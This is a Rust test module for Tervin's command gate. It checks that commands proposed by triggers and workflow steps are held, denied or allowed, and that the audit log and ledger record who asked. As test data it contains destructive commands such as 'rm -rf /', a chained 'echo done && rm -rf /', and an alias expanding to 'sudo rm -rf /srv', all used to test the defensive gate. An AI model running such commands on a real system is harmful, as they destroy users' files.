                assert_eq!(payload["run"], serde_json::json!(["cargo check"]));
                assert!(payload["withheld"].is_null());
            }
        }
    }

    /// The attachment a trigger sends, as it crosses from TypeScript into Rust.
    ///
    /// `ui/src/lib/triggers.ts` builds this object by hand — there is no shared schema —
    /// and a key spelled differently on either side is a `thread_start` that fails at
    /// the boundary, or worse, one that succeeds with the output missing. So the literal
    /// is written out here in the form the renderer sends it and put through the same
    /// `Deserialize` the command uses.
    mod attachment_contract {
        use super::*;

        #[test]
        fn a_trigger_s_attachment_is_a_block_and_the_context_list_names_the_command() {
            // Character for character what `startOne` puts in `attachments`.
            let request: ThreadStartRequest = serde_json::from_value(serde_json::json!({
                "profile_id": null,
                "prompt": "This build failed. Find the cause.",
                "cwd": "/proj/crates/block-engine",
                "attachments": [{
                    "kind": "block",
                    "block_id": "blk_1",
                    "command": "cargo test",
                    "output": "error[E0308]: mismatched types\n",
                }],
                "task_title": "Trigger “Rust error”: This build failed. Find the cause.",
                "model": null,
                "effort": null,
                "permission_mode": null,
                "resume_id": null,
            }))
            .expect("the renderer's own object");

            let [attachment] = &request.attachments[..] else {
                panic!("expected exactly one attachment");
            };
            // What every surface that lists a Thread's context draws, and what spec 07.4
            // means by "the Thread's context list names it": the adapters put this
            // string into `ContextAttached` as the prompt is sent.
            assert_eq!(attachment.describe(), "block: cargo test");
            // And the output survives the crossing, which is the part that would fail
            // silently: an attachment whose text was dropped still describes the same.
            assert_eq!(
                attachment.to_prompt_text().as_deref(),
                Some(
                    "Command that was run in Tervin:\n```\n$ cargo test\nerror[E0308]: mismatched types\n\n```"
                )
            );
        }
    }

    /// What `rules_evaluate` leaves behind when its answer decides whether Tervin writes
    /// bytes into a pane.
    ///
    /// The decision itself belongs to `rules-engine`, which tests its own classifier
    /// against the real command strings. What is asserted here is the record, and the two
    /// askers that get one have two different reasons for it: a trigger fires with nobody
    /// watching, so the audit is the only place that can say a command was ever proposed
    /// on its behalf; a `.tervin/` step has somebody watching and a ledger Run coming, so
    /// without a row that Run cannot name the gate it passed. The module keeps its name
    /// because the trigger cases are most of it.
    mod trigger_audit {
        use super::*;

        /// The gate as the application wires it, minus the window: the real engine with
        /// the default rule set, a real database, and a shell that was asked and had no
        /// aliases.
        ///
        /// The store is in memory rather than on disk because nothing here reads it
        /// twice, and an audit row is written and read within one test.
        fn gate() -> (
            RulesEngine,
            block_engine::Store,
            crate::origin::PendingOrigins,
        ) {
            let rules = RulesEngine::new();
            for rule in rules_engine::default_rules() {
                rules.add_rule(rule);
            }
            (
                rules,
                block_engine::Store::open_in_memory().expect("an in-memory store"),
                crate::origin::PendingOrigins::default(),
            )
        }

        fn aliases() -> ShellAliases {
            ShellAliases {
                enumerated: true,
                ..Default::default()
            }
        }

        #[test]
        fn a_request_is_recorded_before_anything_can_answer_it() {
            // #502: a held request can be answered at once, and its answer's row must come
            // after this one. The database is kept busy, so a row not yet written shows.
            let dir = tempfile::tempdir().unwrap();
            let path = dir.path().join("workspace.sqlite3");
            let store = block_engine::Store::open(&path).unwrap();
            let (rules, _, origins) = gate();
            let other = rusqlite::Connection::open(&path).unwrap();
            other.execute_batch("BEGIN IMMEDIATE").unwrap();
            std::thread::scope(|s| {
                let asked = s.spawn(|| {
                    evaluate_action(
                        &rules,
                        &store,
                        &origins,
                        &aliases(),
                        "rm -rf /",
                        "/Users/dev/proj",
                        Asker::Trigger("Rust error"),
                        rules_engine::Ground::default(),
                    )
                });
                std::thread::sleep(std::time::Duration::from_millis(300));
                let held = rules.pending_count();
                other.execute_batch("COMMIT").unwrap();
                assert_eq!(held, 0, "held before its requested row was written");
                assert!(matches!(
                    asked.join().unwrap().decision,
                    Decision::RequireApproval { .. }
                ));
            });
            let audit = store.recent_audit(10).unwrap();
            assert!(audit.iter().any(|r| r.phase == "requested"));
        }

        #[test]
        fn a_trigger_s_push_the_scan_refuses_is_denied_with_the_scan_as_authority_and_nothing_held()
        {
            // Spec 026 FR-002: `evaluate_action` is the scan's second caller.
            let dir = tempfile::tempdir().unwrap();
            let (script, ran) = (dir.path().join("guard"), dir.path().join("ran"));
            std::fs::write(
                &script,
                format!(
                    "cat > '{}'\nprintf '%s\\n' '{}'\n",
                    ran.display(),
                    r#"{"hookSpecificOutput":{"permissionDecision":"deny","permissionDecisionReason":"stand-in found ███"}}"#
                ),
            )
            .unwrap();
            let guard = || {
                Some(crate::publish_guard::Guard {
                    node: "/bin/sh".into(),
                    script: script.clone(),
                    env: Vec::new(),
                })
            };
            let (rules, store, origins) = gate();
            let at = |host, line| {
                evaluate_action_on(
                    host,
                    &rules,
                    &store,
                    &origins,
                    &aliases(),
                    line,
                    "/Users/dev/proj",
                    Asker::Trigger("Release"),
                    rules_engine::Ground::default(),
                    &guard,
                )
            };
            // On another host the repository the line pushes is not here to read.
            let elsewhere = at("devbox", "git push origin main");
            assert!(matches!(
                elsewhere.decision,
                Decision::RequireApproval { .. }
            ));
            assert!(!ran.exists());
            assert_eq!(rules.pending_count(), 1);

            let result = at(LOCAL_HOST, "git push origin main");
            match &result.decision {
                Decision::Deny { reason, .. } => assert_eq!(reason, "stand-in found ███"),
                other => panic!("{other:?}"),
            }
            assert_eq!(rules.pending_count(), 1, "nothing more is held");
            assert_eq!(result.origin, None);
            let audit = store.recent_audit(10).unwrap();
            let denied = audit
                .iter()
                .find(|r| r.decision.as_deref() == Some("denied"))
                .expect("the refusal is recorded");
            assert_eq!(denied.authority.as_deref(), Some("publish-guard"));
        }

        #[test]
        fn a_trigger_or_step_allow_tervin_could_not_record_is_refused() {
            // #587: Tervin sends these itself, so not unrecorded.
            let (rules, _, origins) = gate();
            let (store, _dir) = crate::recorder::will_not_record();
            for asker in [Asker::Trigger("Rust error"), Asker::Step] {
                let result = evaluate_action(
                    &rules,
                    &store,
                    &origins,
                    &aliases(),
                    "ls",
                    "/Users/dev/proj",
                    asker,
                    rules_engine::Ground::default(),
                );
                match &result.decision {
                    Decision::Deny { reason, .. } => assert!(reason.contains("audit log")),
                    other => panic!("an unrecorded allow went ahead: {other:?}"),
                }
                assert_eq!(result.origin, None);
            }
        }

        #[test]
        fn a_command_a_trigger_asked_about_is_recorded_as_the_trigger_asking() {
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "rm -rf /",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                // A test standing nowhere in particular: no worktree, no project and no
                // home, so every path in these commands places as elsewhere. None of these
                // cases is about where a path landed.
                rules_engine::Ground::default(),
            );

            // Held for a person, which is the decision this route is built around.
            match &result.decision {
                Decision::RequireApproval { request } => {
                    assert_eq!(request.actor, "trigger “Rust error”");
                    // A denial at the sheet stops the bytes being written, so the sheet
                    // must not say "observed".
                    assert!(request.interceptable);
                }
                other => panic!("expected an approval request, got {other:?}"),
            }

            let audit = store.recent_audit(10).expect("reading the audit");
            let requested: Vec<_> = audit.iter().filter(|r| r.phase == "requested").collect();
            assert_eq!(
                requested.len(),
                1,
                "a trigger asked and it was not recorded"
            );
            assert_eq!(requested[0].actor, "trigger “Rust error”");
            assert_eq!(requested[0].action, "rm -rf /");
            // Nothing was decided yet: the question is on screen, and `rules_resolve`
            // writes the row when a person answers it. A "decided" row here would be
            // Tervin recording a decision nobody has taken.
            assert!(
                audit.iter().all(|r| r.phase != "decided"),
                "an unanswered request was recorded as decided"
            );
        }

        /// One Block, as the shell would report it, in a pane and a directory of its own.
        fn ran(pane: &tervin_core::PaneId, command: &str, cwd: &str) -> block_engine::Block {
            let mut block = block_engine::Block::new(
                pane.clone(),
                tervin_core::SessionId::new(),
                command,
                cwd,
                "local",
            );
            block.ended_at = Some(tervin_core::now());
            block.status = block_engine::BlockStatus::Succeeded;
            block.exit_code = Some(0);
            block
        }

        /// The write `lib/steprunner.ts` makes after the gate has allowed a step. This is
        /// the half `evaluate_action` cannot do and must not assume, see [`crate::origin`],
        /// and `a_trigger_the_rules_allowed_and_nobody_submitted_names_nothing` below for
        /// what happens when it does not arrive.
        fn submitted(
            origins: &crate::origin::PendingOrigins,
            pane: &tervin_core::PaneId,
            allowed: &EvaluationResult,
        ) {
            let origin = allowed.origin.expect("the gate recorded no dispatch");
            origins.written_to_a_pane(pane.as_str(), origin);
        }

        #[test]
        fn blocks_claimed_in_the_order_they_finished_keep_their_own_dispatch_however_they_are_written(
        ) {
            // #306, item 2: two triggers send one line to one pane; each Block's row was
            // written by a worker of its own, and the second's could claim the first's
            // dispatch. The claim is taken as each Block finishes, so write order is free.
            let (rules, store, origins) = gate();
            let pane = tervin_core::PaneId::new();
            for name in ["First", "Second"] {
                let allowed = evaluate_action(
                    &rules,
                    &store,
                    &origins,
                    &aliases(),
                    "cargo fmt",
                    "/Users/dev/proj",
                    Asker::Trigger(name),
                    rules_engine::Ground::default(),
                );
                submitted(&origins, &pane, &allowed);
            }
            let first = ran(&pane, "cargo fmt", "/Users/dev/proj");
            let second = ran(&pane, "cargo fmt", "/Users/dev/proj");
            let (one, two) = (origins.claim(&first), origins.claim(&second));
            crate::ledger::record_claimed_block(&store, two, &second).unwrap();
            crate::ledger::record_claimed_block(&store, one, &first).unwrap();
            let named = |block: &block_engine::Block| {
                store
                    .recent_runs(2)
                    .unwrap()
                    .into_iter()
                    .find(|r| r.run.block_id.as_ref() == Some(&block.id))
                    .map(|r| r.run.actor)
            };
            let trigger = |name: &str| {
                Some(block_engine::run::Actor::Trigger {
                    name: name.to_string(),
                })
            };
            assert_eq!(named(&first), trigger("First"));
            assert_eq!(named(&second), trigger("Second"));
        }

        #[test]
        fn a_command_a_trigger_was_allowed_to_run_is_the_triggers_in_the_ledger() {
            // The whole route, through the real engine and the real database: a trigger
            // puts a command to Tervin Rules, is allowed, and the Run written when that
            // command ends says who dispatched it. It used to say `human` — *a person at
            // a prompt in this window* — about work nobody was present for, and
            // `Actor::Trigger` had no producer in the workspace at all.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );
            assert!(
                matches!(result.decision, Decision::Allow { .. }),
                "{:?}",
                result.decision
            );

            let pane = tervin_core::PaneId::new();
            submitted(&origins, &pane, &result);
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "cargo fmt", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row")
            .expect("a finished block wrote no row");

            assert_eq!(
                store.recent_runs(1).expect("could not read the ledger")[0]
                    .run
                    .actor,
                block_engine::run::Actor::Trigger {
                    name: "Rust error".to_string()
                }
            );
        }

        #[test]
        fn a_gate_a_trigger_passed_is_the_gate_the_ledger_reports() {
            // The second lie in the same row, through the real engine and the shipped rule
            // set. Tervin held this command, an enforceable rule allowed it, and both
            // halves went into the audit table — and the Run said `ungated`, which reads
            // as *no rule asked about this* beside a command a rule had just answered. The
            // decision was three columns away the whole time, written with `thread_id` NULL
            // where nothing could ask for it.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );
            assert!(
                matches!(result.decision, Decision::Allow { .. }),
                "{:?}",
                result.decision
            );

            let pane = tervin_core::PaneId::new();
            submitted(&origins, &pane, &result);
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "cargo fmt", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row")
            .expect("a finished block wrote no row");

            let row = &store.recent_runs(1).expect("could not read the ledger")[0].run;
            assert_eq!(row.gate, block_engine::run::Gate::EnforcedAllow);
            assert!(
                row.gate.was_enforceable(),
                "a command an enforceable rule allowed still reads as ungated"
            );
            // The ledger and the audit trail have to be one story about the same command,
            // which is why the gate is read back out of that table rather than remembered
            // in a second place that could disagree with it.
            let decided = store
                .recent_audit(10)
                .expect("reading the audit")
                .into_iter()
                .find(|r| r.phase == "decided")
                .expect("the allow was not recorded");
            assert_eq!(decided.decision.as_deref(), Some("allowed"));
        }

        #[test]
        fn a_gate_a_workflow_step_passed_is_the_gate_the_ledger_reports() {
            // The same lie, in the row of the one route that asks as the user. A
            // `.tervin/` step is `human` by decision and that is not what was wrong: the
            // gate beside the name was. Tervin held this command — a denial here means
            // `lib/steprunner.ts` writes no bytes — an enforceable rule allowed it, and
            // the Run said *no rule asked about this*, because nothing wrote the pair for
            // an actor that was the user and neither of `gate_of`'s keys had a row to
            // reach.
            //
            // Both columns are asserted, and that is the whole shape of the fix: `Asker`
            // decides whether the decision is recorded, and it must not decide who asked.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Step,
                rules_engine::Ground::default(),
            );
            assert!(
                matches!(result.decision, Decision::Allow { .. }),
                "{:?}",
                result.decision
            );

            let pane = tervin_core::PaneId::new();
            submitted(&origins, &pane, &result);
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "cargo fmt", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row")
            .expect("a finished block wrote no row");

            let row = &store.recent_runs(1).expect("could not read the ledger")[0].run;
            assert_eq!(row.gate, block_engine::run::Gate::EnforcedAllow);
            assert_eq!(
                row.actor,
                block_engine::run::Actor::Human,
                "a step acquired an actor as a side effect of getting its gate right"
            );

            // The audit's own half, and the actor in it is `user` rather than a name of
            // this route's own. A step is a person using a tool; a fifth actor string here
            // would be the ledger and the gate answering "who did this" in two different
            // vocabularies. docs/ARCHITECTURE.md carries the arm that was declined.
            let decided = store
                .recent_audit(10)
                .expect("reading the audit")
                .into_iter()
                .find(|r| r.phase == "decided")
                .expect("the allow was not recorded");
            assert_eq!(decided.decision.as_deref(), Some("allowed"));
            let asked = store
                .recent_audit(10)
                .expect("reading the audit")
                .into_iter()
                .find(|r| r.phase == "requested")
                .expect("the step's request was not recorded");
            assert_eq!(asked.actor, "user");
        }

        #[test]
        fn a_step_the_rules_allowed_and_nothing_submitted_lends_its_gate_to_nothing() {
            // The over-claim this route can produce and the trigger route cannot. A step
            // has no name to put on somebody else's Block — it carries `Actor::Human`,
            // which is what the row said anyway — but it does carry a gate, and
            // `EnforcedAllow` beside a command a person typed at their own prompt is a
            // sentence about Tervin's own involvement that is false. Every reason
            // `lib/steprunner.ts` ends a run after the allow and before the write is a way
            // to reach this, and running the command by hand afterwards is the ordinary
            // next thing to do.
            let (rules, store, origins) = gate();
            evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Step,
                rules_engine::Ground::default(),
            );

            let pane = tervin_core::PaneId::new();
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "cargo fmt", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row")
            .expect("a finished block wrote no row");

            let row = &store.recent_runs(1).expect("could not read the ledger")[0].run;
            assert_eq!(
                row.gate,
                block_engine::run::Gate::Ungated,
                "a gate nothing was submitted for was reported for a command a person ran"
            );
            assert_eq!(row.actor, block_engine::run::Actor::Human);
        }

        #[test]
        fn a_trigger_the_rules_allowed_and_nobody_submitted_names_nothing() {
            // **The claim this route has to get right and did not.** Tervin Rules allowing
            // a trigger's command is a decision, and it is a whole renderer away from
            // anything being sent: `lib/steprunner.ts` re-checks that the line is still one
            // command, that the pane is still observed and that the run has not been
            // cancelled, all *after* the gate has answered, and every one of those ends the
            // run with nothing written.
            //
            // The user then runs the command themselves, which is the ordinary thing to do
            // after watching a trigger propose one — and filing their row under the
            // trigger's name is not the wrong default this feature replaced. It is Tervin
            // saying a person did not do a thing they did, in the one table it asks to be
            // believed about. What stops it is that a gated origin is not claimable at all.
            let (rules, store, origins) = gate();
            evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );

            // No `submitted`: the run ended between the answer and the write.
            let pane = tervin_core::PaneId::new();
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "cargo fmt", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row")
            .expect("a finished block wrote no row");

            assert_eq!(
                store.recent_runs(1).expect("could not read the ledger")[0]
                    .run
                    .actor,
                block_engine::run::Actor::Human,
                "a command nothing was written for was filed under a trigger's name"
            );
        }

        #[test]
        fn a_trigger_does_not_name_the_same_command_run_at_another_prompt() {
            // Two panes open on one project, which is how anybody works: the trigger's
            // line goes to one of them and the person is typing in the other. Every clause
            // but the pane matches, and the person's command finishes first — so before the
            // dispatch knew its pane, their row said `trigger “Rust error”` and the
            // trigger's own row, arriving second, said `human`. Two rows wrong, and the
            // one that mattered was the person's.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );

            let (theirs, mine) = (tervin_core::PaneId::new(), tervin_core::PaneId::new());
            submitted(&origins, &theirs, &result);
            for pane in [&mine, &theirs] {
                crate::ledger::record_block(
                    &store,
                    &origins,
                    &ran(pane, "cargo fmt", "/Users/dev/proj"),
                )
                .expect("the ledger refused the row");
            }

            let rows = store.recent_runs(2).expect("could not read the ledger");
            assert_eq!(
                rows[0].run.actor,
                block_engine::run::Actor::Trigger {
                    name: "Rust error".to_string()
                },
                "the dispatch's own block was left as the user's"
            );
            assert_eq!(
                rows[1].run.actor,
                block_engine::run::Actor::Human,
                "a command at another prompt was filed under the trigger's name"
            );
        }

        #[test]
        fn a_person_running_the_same_command_after_a_trigger_did_is_still_the_person() {
            // The failure mode a match on the command line alone would introduce, and it
            // is worse than the defect being fixed: a person retyping what they just
            // watched a trigger run is the ordinary thing to do, and a queue that answered
            // twice would file their command under the trigger's name.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "cargo fmt",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );

            let pane = tervin_core::PaneId::new();
            submitted(&origins, &pane, &result);
            for _ in 0..2 {
                crate::ledger::record_block(
                    &store,
                    &origins,
                    &ran(&pane, "cargo fmt", "/Users/dev/proj"),
                )
                .expect("the ledger refused the row");
            }

            let rows = store.recent_runs(2).expect("could not read the ledger");
            assert_eq!(
                rows[0].run.actor,
                block_engine::run::Actor::Human,
                "the second command in that pane took a name that had already been spent"
            );
            assert_eq!(
                rows[1].run.actor,
                block_engine::run::Actor::Trigger {
                    name: "Rust error".to_string()
                }
            );
            // And neither does their row take the gate the trigger's passed. The allow is
            // still in the audit table under this exact command line, which is what a
            // lookup keyed on the text would find; what keeps it off this row is that the
            // dispatch carrying the id was spent on the row above.
            assert_eq!(
                rows[0].run.gate,
                block_engine::run::Gate::Ungated,
                "a person's command inherited the gate the trigger's had passed"
            );
            assert_eq!(rows[1].run.gate, block_engine::run::Gate::EnforcedAllow);
        }

        #[test]
        fn a_trigger_a_rule_refuses_dispatches_nothing_and_names_nothing() {
            // A denial sends no bytes, so there is no command for the ledger to attribute.
            // Leaving a dispatch behind here would put a trigger's name on whatever the
            // user typed next that happened to read the same.
            let (rules, store, origins) = gate();
            let mut rule = rules_engine::PolicyRule::new(
                "No deploys from triggers",
                rules_engine::Pattern::Prefix {
                    prefix: "deploy.sh".to_string(),
                },
                rules_engine::Effect::Deny,
            );
            rule.reason = "Deploys are not run unattended.".to_string();
            rules.add_rule(rule);

            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "deploy.sh prod",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                rules_engine::Ground::default(),
            );

            // A denial leaves nothing behind for a write to promote, so a person running the
            // refused command by hand names nobody.
            assert_eq!(result.origin, None);
            let pane = tervin_core::PaneId::new();
            crate::ledger::record_block(
                &store,
                &origins,
                &ran(&pane, "deploy.sh prod", "/Users/dev/proj"),
            )
            .expect("the ledger refused the row");

            assert_eq!(
                store.recent_runs(1).expect("could not read the ledger")[0]
                    .run
                    .actor,
                block_engine::run::Actor::Human
            );
        }

        #[test]
        fn a_trigger_a_rule_refuses_leaves_the_refusal_in_the_audit() {
            let (rules, store, origins) = gate();
            let mut rule = rules_engine::PolicyRule::new(
                "No deploys from triggers",
                rules_engine::Pattern::Prefix {
                    prefix: "deploy.sh".to_string(),
                },
                rules_engine::Effect::Deny,
            );
            rule.reason = "Deploys are not run unattended.".to_string();
            rules.add_rule(rule);

            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "deploy.sh prod",
                "/Users/dev/proj",
                Asker::Trigger("Build finished"),
                // A test standing nowhere in particular: no worktree, no project and no
                // home, so every path in these commands places as elsewhere. None of these
                // cases is about where a path landed.
                rules_engine::Ground::default(),
            );
            assert!(matches!(result.decision, Decision::Deny { .. }));

            let audit = store.recent_audit(10).expect("reading the audit");
            // Both halves of the story. A record of the question with no answer would
            // leave "was this refused, or is it still waiting?" unanswerable later.
            let asked = audit
                .iter()
                .find(|r| r.phase == "requested")
                .expect("the trigger's request was not recorded");
            assert_eq!(asked.actor, "trigger “Build finished”");
            let decided = audit
                .iter()
                .find(|r| r.phase == "decided")
                .expect("the refusal was not recorded");
            assert_eq!(decided.decision.as_deref(), Some("denied"));
            assert_eq!(
                decided.detail.as_deref(),
                Some("Deploys are not run unattended.")
            );
        }

        #[test]
        fn a_safe_head_does_not_hide_a_dangerous_tail_from_a_trigger() {
            // A trigger's `Run` action is one string, and a shell will happily take two
            // commands in it. The eye lands on the head, so this is the shape a hostile
            // or careless `.tervin/triggers.toml` takes: something innocuous, `&&`, and
            // the thing that actually matters. The line reaches the gate whole —
            // `steprunner` puts the whole string to `rules_evaluate`, this function
            // hands the whole string to `RulesEngine::evaluate` — and the split that
            // makes the tail visible is `classify::split_segments`, four crates away.
            // Remove it and this returns `Allow`, and the trigger runs `rm -rf /` with
            // nobody present for the sheet that was never raised.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "echo done && rm -rf /",
                "/Users/dev/proj",
                Asker::Trigger("Build finished"),
                // A test standing nowhere in particular: no worktree, no project and no
                // home, so every path in these commands places as elsewhere. None of these
                // cases is about where a path landed.
                rules_engine::Ground::default(),
            );

            let request = match &result.decision {
                Decision::RequireApproval { request } => request,
                other => panic!("a compound line's dangerous tail was not gated: {other:?}"),
            };
            // No default rule matches either half by pattern — `default_rules` names
            // sudo, force push, hard reset, clean, publish and ssh-keygen — so the
            // classifier is the only thing that can have held this, and it held it on
            // the tail.
            assert_eq!(request.risk.level, tervin_core::RiskLevel::Critical);
            assert!(request
                .risk
                .categories
                .contains(&tervin_core::RiskCategory::Destructive));
            assert_eq!(request.actor, "trigger “Build finished”");
            // The sheet shows what will run, which is both commands. A request naming
            // only the head would be asking about something else.
            assert_eq!(request.action, "echo done && rm -rf /");

            let audit = store.recent_audit(10).expect("reading the audit");
            let requested = audit
                .iter()
                .find(|r| r.phase == "requested")
                .expect("the trigger's request was not recorded");
            assert_eq!(requested.action, "echo done && rm -rf /");

            // The contrast that makes the assertions above load-bearing rather than
            // incidental: the head on its own runs unasked. `classify` is
            // `assess(&split_segments(command))`, so a `split_segments` that stopped
            // splitting would read the whole line as this `echo` with three odd
            // arguments and reach exactly this decision for it.
            let head = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "echo done",
                "/Users/dev/proj",
                Asker::Trigger("Build finished"),
                // A test standing nowhere in particular: no worktree, no project and no
                // home, so every path in these commands places as elsewhere. None of these
                // cases is about where a path landed.
                rules_engine::Ground::default(),
            );
            assert!(
                matches!(head.decision, Decision::Allow { .. }),
                "{:?}",
                head.decision
            );
        }

        #[test]
        fn a_command_a_person_pressed_a_control_for_writes_no_row_of_its_own() {
            // The asymmetry is deliberate rather than an omission, and it is narrower
            // than "the user": a `.tervin/` step asks as the user too and *does* write
            // rows, because its allow ends in bytes at a prompt and a ledger Run that has
            // to be able to name the decision. `Asker::Person` is the arm where nothing
            // follows the allow, so there is nothing anybody could later be misled about
            // — and `rules_resolve` still records whatever a held request is answered
            // with.
            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases(),
                "rm -rf /",
                "/Users/dev/proj",
                Asker::Person,
                // A test standing nowhere in particular: no worktree, no project and no
                // home, so every path in these commands places as elsewhere. None of these
                // cases is about where a path landed.
                rules_engine::Ground::default(),
            );
            match &result.decision {
                Decision::RequireApproval { request } => assert_eq!(request.actor, "user"),
                other => panic!("expected an approval request, got {other:?}"),
            }
            assert!(store
                .recent_audit(10)
                .expect("reading the audit")
                .is_empty());
        }

        #[test]
        fn what_the_gate_read_is_what_the_audit_names_when_an_alias_changed_it() {
            // The risk of `deploy` is entirely the risk of what it expands to, so the
            // gate reads the expansion — and a row naming the word the trigger carried
            // would describe a command nobody assessed.
            let mut aliases = aliases();
            aliases
                .aliases
                .insert("deploy".to_string(), "sudo rm -rf /srv".to_string());

            let (rules, store, origins) = gate();
            let result = evaluate_action(
                &rules,
                &store,
                &origins,
                &aliases,
                "deploy",
                "/Users/dev/proj",
                Asker::Trigger("Rust error"),
                // A test standing nowhere in particular: no worktree, no project, no home, so
                // every path in these commands places as elsewhere. None of these cases is
                // about where a path landed.
                rules_engine::Ground::default(),
            );
            // Returned as well as used, so the sheet can show what the word became.
            assert_eq!(
                result
                    .expansion
                    .expect("an alias changed the line")
                    .expanded,
                "sudo rm -rf /srv"
            );

            let audit = store.recent_audit(10).expect("reading the audit");
            let asked = audit
                .iter()
                .find(|r| r.phase == "requested")
                .expect("the trigger's request was not recorded");
            assert_eq!(asked.action, "sudo rm -rf /srv");
        }
    }

    #[test]
    fn the_help_parsing_setting_is_off_until_it_is_stored() {
        // Against a real store rather than a map: the claim is about what a fresh
        // profile's database answers, and the thing that would break it — a default row
        // written at startup, a key spelled differently at one end — lives in the
        // database rather than in the reader.
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");

        assert_eq!(
            store.kv_get(HELP_PARSING_KEY).expect("reading the setting"),
            None,
            "a fresh profile already has a row for `--help` parsing"
        );
        assert_eq!(
            HelpParsing::from_setting(
                store
                    .kv_get(HELP_PARSING_KEY)
                    .expect("reading the setting")
                    .as_deref()
            ),
            HelpParsing::Off,
        );

        // The two spellings Settings writes, read back through the same key it writes
        // to. A rename on either side turns this red, which is the only thing holding
        // the Rust constant and the TypeScript string together.
        store.kv_set(HELP_PARSING_KEY, "true").expect("storing on");
        assert_eq!(
            HelpParsing::from_setting(store.kv_get(HELP_PARSING_KEY).unwrap().as_deref()),
            HelpParsing::On,
        );
        store
            .kv_set(HELP_PARSING_KEY, "false")
            .expect("storing off");
        assert_eq!(
            HelpParsing::from_setting(store.kv_get(HELP_PARSING_KEY).unwrap().as_deref()),
            HelpParsing::Off,
        );
    }

    /// Every key another writer owns, by that writer's own constant (#261).
    fn keys_another_command_owns() -> Vec<String> {
        let root = std::path::Path::new("/tmp/a-project");
        vec![
            crate::state::consent_key(root),
            format!("{}2f746d70", crate::state::WORKSPACE_CONSENT_BYTES_PREFIX),
            format!("{}an-id", crate::state::USER_RULE_PREFIX),
            format!("{}built_in.sudo", crate::state::RULE_SWITCH_PREFIX),
            crate::state::CTL_KEY.to_string(),
            crate::state::TRIGGERS_KEY.to_string(),
            crate::state::RETENTION_KEY.to_string(),
            crate::hotkey::HOTKEY_KEY.to_string(),
            crate::hotkey::QUICK_HOTKEY_KEY.to_string(),
            crate::state::NOTIFICATIONS_KEY.to_string(),
            crate::macos::keep_awake::SETTING.to_string(),
            crate::connection_profiles::STORE_KEY.to_string(),
            crate::state::LAST_PROJECT_KEY.to_string(),
            crate::mcp_server::SEEN_KEY.to_string(),
        ]
    }

    #[test]
    fn settings_set_cannot_record_consent_the_consent_command_did_not_check() {
        // #261's own input: the record `workspace_dir_consent` writes only after comparing
        // the listing's digest with the directory as it is now, written with no comparison.
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let root = tempfile::tempdir().expect("a scratch directory");
        let digest = block_engine::workspace_dir::discover(root.path()).digest;
        let record = serde_json::json!({ "digest": digest, "at": "2026-11-19T00:00:00Z" });

        let refused = write_setting(
            &store,
            &crate::state::consent_key(root.path()),
            &record.to_string(),
        )
        .expect_err("settings_set wrote a consent record");

        assert_eq!(refused.code, "reserved_setting");
        assert!(
            refused.message.contains("workspace_dir_consent"),
            "{}",
            refused.message
        );
        assert_eq!(
            crate::state::read_consent(&store, root.path(), &digest),
            crate::state::Consent::Unasked,
        );
    }

    #[test]
    fn settings_set_refuses_every_key_another_command_owns() {
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        for key in keys_another_command_owns() {
            let refused =
                write_setting(&store, &key, "on").expect_err(&format!("settings_set wrote {key}"));
            assert_eq!(refused.code, "reserved_setting", "{key}");
            assert!(
                refused.message.contains("Nothing was changed"),
                "{key}: {}",
                refused.message
            );
            assert_eq!(store.kv_get(&key).expect("reading it back"), None, "{key}");
        }
    }

    #[test]
    fn settings_set_still_writes_the_keys_the_window_writes() {
        // The keys `settingsSet(` names under `ui/src` on 2026-11-20. The Touch ID switch,
        // the clipboard grants and the disclosure preferences among them: each is read and
        // decided by the window or is a preference, so nothing outside it trusts the row
        // as a record of a check.
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        for key in [
            "appearance",
            "customThemes",
            "keybindings",
            "keybindings.custom",
            "disclosureLevel",
            "inspectorOpen",
            "railExpanded",
            "listColumnWidth",
            "mcp.server_enabled",
            HELP_PARSING_KEY,
            crate::macos::touch_id::SETTING_KEY,
            "plan.view.thread_1",
